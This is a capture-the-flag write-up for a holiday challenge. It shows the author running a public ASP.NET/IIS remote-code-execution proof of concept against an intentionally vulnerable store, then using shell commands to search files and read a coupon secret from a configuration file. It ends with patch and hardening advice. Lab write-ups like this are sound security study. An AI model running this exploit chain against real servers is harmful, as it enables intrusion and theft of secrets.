+++
title = 'NemetwIISt'
subtitle = 'Bonus objective · no points'
date = 2026-12-20T10:49:48+01:00
draft = false
weight = 23
description = 'Using the NemesIIS flaw to find and redeem the arcade coupon.'
summary = 'Legacy ASP.NET path handling let a request execute in the IIS worker. A configuration-file coupon was then validated through the real storefront, while a forged arcade score was rejected.'
tags = ['HHC2026']
categories = ['Challenge']
showTableOfContents = true
showReadingTime = true
+++

{{< katex >}}

![Jared Folkins](/characters/jaredfolkins-hhc26-v2.webp)

## Objective

| Difficulty | Description |
| ---------- | ----------- |
| N/A | Jared Folkins on the Castle Approach is eyeing a 50% off coupon at the new NemetwIISt Swirl Candy store, but nobody can beat the SantaSlayte arcade machine. Find a way to claim that 50% off coupon. |

## NPC mission statement

> Hey! Jared, from Counter Hack. Have you tried the candy at NemetwIISt? I've had four swirls. Maybe five. I lost count around the time my hat got loose.
>
> Don't mind the shrinking. It comes and goes. The label says "may cause youthfulness." I read it after.
>
> See the SantaSlayte cabinet out front? Beat it and the store hands you a 50% off coupon. Nobody's beaten it. I watched an elf try for six hours, and he walked away taller than me.
>
> I need that coupon. They sell a rocket sleigh in there, and at full price I'll be in a onesie before I can afford it.
>
> Between us, I peeked at what the store runs on. Their ASP.NET is older than I am. Well. Older than I am right now.
>
> It's a bonus round. No points, no pressure, purely for the love of candy. Go get that coupon, however you get there.
>
> You grounded a whole spaceship. I spent the week getting shorter outside a candy store. One of us had a productive holiday.
>
> Thanks for saving the sky. I'd like to grow up under it. Again.

## Solution

The initial investigation and shopping-cart screenshot are from my manual `rjohnsen` playthrough. On 21 December I used the established `reedphish` account for a separate, writeup-guided replay. I distinguish those observations below; a replay on an already completed account does not establish independent discovery.

### Initial observations

The challenge launch led to a candy storefront advertising a 50% discount for beating the SantaSlayte arcade record.

![Starting the NemetwIISt challenge instance](/images/nemetwIISt-1.png)

![Storefront promotion and SantaSlayte link](/images/nemetwIISt-2.png)

![SantaSlayte arcade cabinet](/images/nemetwiist-3.png)

The storefront said a score of 100,000 points would unlock the coupon; the displayed staff record was 99,999. Jared's comment about old ASP.NET suggested a second route. I followed that lead because the objective explicitly allowed finding another way to claim the coupon.

### Investigation

#### Testing the legacy ASP.NET path

I first tried to construct the NemesIIS request manually. IIS rejected my overlong URL with HTTP 400 stating `The length of the URL for this request exceeds the configured maxUrlLength value.`

I moved to a published proof of concept and checked its result against the live instance: [luizviana/iis2shell](https://github.com/luizviana/iis2shell). The script I ran is [`iis2shell.py`](https://github.com/luizviana/iis2shell/blob/main/iis2shell.py). The repository describes it as a single Python script with no additional dependencies. Running it without `--cmd` starts an interactive prompt.

From Debian, in `/tmp/NemeTwiist/iis2shell`, I ran:

```bash
python3 iis2shell.py https://nemetwiist-4fp3mmy24c3zn.gx.holidayhackchallenge.com/

[+] RCE confirmado via x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515: NEMESIS_OK
[*] Command shell in the IIS worker process. Each command runs in a fresh cmd.exe; exit quits.
nemesiis>
```

The script constructed the exploit request and selected the WinSxS `default.aspx` path shown in its output. The README describes the chain: legacy ASP.NET path handling and cookieless-session rewriting direct the request to a language-less page; its path is incorporated into VB compilation, where the injected initializer runs before a later path error.

#### Mapping the coupon flow

With command execution confirmed, I looked at the IIS site configuration and storefront JavaScript to distinguish the arcade score endpoint from the coupon endpoint.

At the `nemesiis>` prompt, I searched the game scripts for the game-over message.

```cmd
findstr /s /i /n /c:"nemetwiist_gameover" /c:"postMessage" C:\inetpub\wwwroot\*.js

C:\inetpub\wwwroot\assets\store.js:1108:      || event.data?.type !== 'nemetwiist_gameover') return;
C:\inetpub\wwwroot\js\client.js:174:    window.parent.postMessage({ type: 'nemetwiist_gameover', score: state.sc }, '*');
```

The game sent its final score to the parent page, which posted it to `/api/redeem`. The coupon form used the separate `/redeem` endpoint. I checked how it retained the launch ID from the storefront URL and submitted it with the code.

```cmd
findstr /n /i /c:"function api" /c:"const RID" /c:"RID =" C:\inetpub\wwwroot\assets\store.js

5:  const RID = (function () {
393:  async function api(url, method = 'GET', payload) {

findstr /n /i /c:"fetch(" /c:"URLSearchParams" /c:"RID" C:\inetpub\wwwroot\assets\store.js

6:    const q = new URLSearchParams(location.search);
7:    const fromUrl = (q.get('rid') || q.get('id') || '').trim();
1029: const data = await api('/redeem', 'POST', { code, rid: RID });
```

This showed the two routes: `/api/redeem` checked game scores; `/redeem` checked coupon codes and recorded completion. As a quick check of the advertised score route, I submitted 100,000 directly:

```bash
curl -i -sS 'https://nemetwiist-wa7rql3rv2qrh.gx.holidayhackchallenge.com/api/redeem?id=fa904616-4d41-4288-bd10-07e6ca1a00d2&username=rjohnsen' \
  -H 'Content-Type: application/json' \
  --data '{"score":100000}'

{"won":false,"flagged":true,"score":100000,"needed":100000,"message":"Score rejected by anti-cheat. Nice try, elf."}
```

The IIS configuration explained why the old ASP.NET hint mattered. The relevant settings were:

```xml
<httpRuntime maxRequestLength="8192" requestPathInvalidCharacters="" />
<compilation defaultLanguage="vb" debug="false" />
```

There was no `targetFramework` value on `httpRuntime`. The configuration comments identified the legacy path handling and VB compilation as part of the NemesIIS challenge setup. The rewrite rules sent `/api/` and `/ws/` to the Kestrel application on port 5000, while `/redeem` was forwarded to a service on the Windows host.

#### Looking for the coupon

I searched the visible IIS web root for coupon and promo references:

```cmd
findstr /s /i /n /p /c:"coupon" /c:"promo" /c:"SantaSlayte" C:\inetpub\wwwroot\*.aspx C:\inetpub\wwwroot\*.config C:\inetpub\wwwroot\*.cs

C:\inetpub\wwwroot\web.config:36:             service running on the Windows HOST (which holds the coupon + turnstile secret).
```

I then listed the application's operations, server, and deployment directories:

```cmd
dir /s /b /a-d C:\app\api\ops C:\app\api\server C:\app\api\deploy

C:\app\api\ops\redeem.config.example.json
C:\app\api\server\coupon.txt
C:\app\api\deploy\site\web.config
```

A server-side note pointed me towards the promo archive:

```cmd
more C:\app\api\server\coupon.txt

__NO_COUPON_HERE__ the working code is hidden in the promo archive; redeem it to finish
```

I followed that lead into `C:\ProgramData\TwIISt\coupon-archive`. The archive was nested and noisy. I listed and opened files beneath several `DO_NOT_DELETE` directories. They contained many plausible strings, a CSV with expired, used, void, and inactive entries, and a log whose sample promo attempts were marked rejected. For example:

```text
CODE,DISCOUNT,EXPIRES,STATUS
MERRYXMASGOLD,50%,EXPIRED,used
NUTCRACKERSALE,50%,2026-12-31,expired
SANTA15,50%,2024-12-31,expired
```

I filtered for an active status; there were no matches.

```cmd
findstr /s /i /p /n /c:",active" /c:" active" C:\ProgramData\TwIISt\coupon-archive\*

[exit 1]
```

The recursive listing returned many marker files; these are three representative results.

```cmd
dir /s /b /a-d C:\ProgramData\TwIISt\coupon-archive\* | findstr /i "DO_NOT_DELETE"

C:\ProgramData\TwIISt\coupon-archive\node_x\data\misc\junk\tmp52\feed\__\archive\sync\DO_NOT_DELETE\cv8jlh533.bak
C:\ProgramData\TwIISt\coupon-archive\node_x\data\misc\junk\tmp52\feed\__\archive\sync\DO_NOT_DELETE\k8oi481fg.log
C:\ProgramData\TwIISt\coupon-archive\stage\DO_NOT_DELETE\otfdr_dz89dc.lst
```

The archive contained plausible codes, but none I tested was accepted. I therefore treated the note as a lead, not proof that the archive held the live code. I then inspected the operations configuration file under `C:\app\api\ops`.

```cmd
type C:\app\api\ops\redeem.config.example.json

{
  "coupon": "BLIZZARDVIP2026FK29Q7",
  "flag": "REPLACE_WITH_FLAG_FROM_CONTENT_SHEET",
  "action": "hard",
  "port": 9100
}
```

This gave me a candidate, `BLIZZARDVIP2026FK29Q7`. Since the file is named `redeem.config.example.json` and contains placeholder flag and challenge-hash values, I verified the code in the storefront.

### Final result

In the manual `rjohnsen` run, I added the Shattered Ice-Orb TwIISt Peppermint Bark ($54) to the bag and applied `BLIZZARDVIP2026FK29Q7`. The storefront displayed “50% OFF UNLOCKED and completion recorded at the North Pole”, reducing the item to $27. The screenshot records that accepted storefront result.

![Coupon accepted in the manual storefront run](/images/nemetwIISt-5.png)

On 21 December 2026, the `reedphish` replay submitted the same code to the live `/redeem` route. Its response returned `valid: true`, `discountPercent: 50` and `completed: true`; the game showed `objNemetwiist_completed`. This confirmed that the documented code still worked, but the account had completed the objective before this replay.

I did not beat SantaSlayte. A direct 100,000-point submission to `/api/redeem` returned `flagged: true`, whereas the coupon route accepted the code. Those are different server checks. The security issue is that a code accepted by the turnstile was readable in an example configuration file within reach of the vulnerable IIS worker.

## NPC closing words

> No way. You got the coupon? Half off! That's the best news I've had since I could reach the counter.
>
> Do me a favor and tell them to patch that server. After I've bought the sleigh.
>
> You grounded a whole spaceship. I spent the week getting shorter outside a candy store. One of us had a productive holiday.
>
> Thanks for saving the sky. I'd like to grow up under it. Again.

## Customer assessment

**Finding and impact.** The NemesIIS request executed code in the IIS worker. That access exposed an example configuration containing a coupon which the separate redemption service accepted. The observed result is a 50% discount and recorded challenge completion. In a comparable deployment, worker-level code execution could disclose readable files and allow misuse of any secrets held there.

**Recommendation.** Apply the .NET Framework security update for CVE-2026-142748, reboot the server and verify the installed update; Microsoft identifies patching as the primary remedy. Set `httpRuntime targetFramework` to 4.6.2 or later as an additional mitigation. Remove live coupons from deployment examples, rotate exposed codes, and keep redemption secrets behind a service identity the web worker cannot read. In staging, replay a harmless marker request and confirm that it produces neither code execution nor a new `App_Web_*.dll`. See [Microsoft's guidance](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/) and its [upgrade advice](https://techcommunity.microsoft.com/blog/azurenetworksecurityblog/addressing-nemesiis-cve-2026-142748-upgrade-guidance-and-azure-waf-mitigations/4580359).

**Limit.** This evidence comes from one intentionally vulnerable challenge instance. It does not establish the configuration, privileges, or reachable services of any production system. The example configuration contained placeholder flag and challenge-hash values; I did not recover or validate those values.

## Hints

- **Jared Folkins, Castle Approach:** His dialogue points to the store's old ASP.NET stack. That in-game hint is quoted above. I did not capture a separate badge-record URL for this bonus objective.
